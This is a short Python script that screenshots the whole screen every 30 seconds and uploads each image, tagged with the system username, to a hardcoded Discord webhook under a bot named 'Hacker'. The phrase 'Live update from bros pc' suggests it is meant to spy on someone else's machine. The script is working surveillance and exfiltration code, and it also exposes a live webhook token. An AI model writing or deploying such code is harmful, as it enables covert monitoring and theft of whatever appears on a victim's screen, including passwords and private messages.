import requests
import time
import pyautogui
import getpass
import os

# --- SETTINGS ---
webhook_url = "https://discord.com/api/webhooks/1487188037669621760/2iI8FN1Y_apSvY2pfOsYTno14bZWWAMtt4nxeW1DbtRhjyv835cjjAZbGx06z-AHYUX-"
interval = 30  
custom_message = "Live update from bros pc" 

# --- CHANGE BOT NAME HERE ---
bot_display_name = "Hacker" # This is the name of the bot user in Discord
username = getpass.getuser() # This is your Mac username (e.g., 'matty')
counter = 1

print(f"Script started. System User: {username}")
print(f"Bot Display Name: {bot_display_name}")

while True:
    try:
        # 1. Set the filename
        file_name = f"{counter}.png"
        
        # 2. Capture screenshot
        screenshot = pyautogui.screenshot()
        screenshot.save(file_name)
        
        # Check if file was actually created
        if os.path.exists(file_name):
            # 3. Prepare the Discord message
            with open(file_name, "rb") as f:
                # This payload sends the bot name AND puts your username in the text
                payload = {
                    "username": bot_display_name, 
                    "content": f"📸 **User:** `{username}` | **Status:** {custom_message} | Image #{counter}"
                }
                files = {"file": (file_name, f, "image/png")}
                
                # Send to Discord
                response = requests.post(webhook_url, data=payload, files=files)
            
            # 4. Success Check
            if response.status_code in [200, 204]:
                print(f"SUCCESS: Image #{counter} sent for user '{username}'.")
                counter += 1  
            else:
                print(f"FAILED: Status code {response.status_code}")
        else:
            print(f"ERROR: {file_name} not found.")

        # 5. Wait for the next round
        time.sleep(interval)

    except KeyboardInterrupt:
        print("\nStopped by user.")
        break
    except Exception as e:
        print(f"Unexpected error: {e}")
        time.sleep(5)
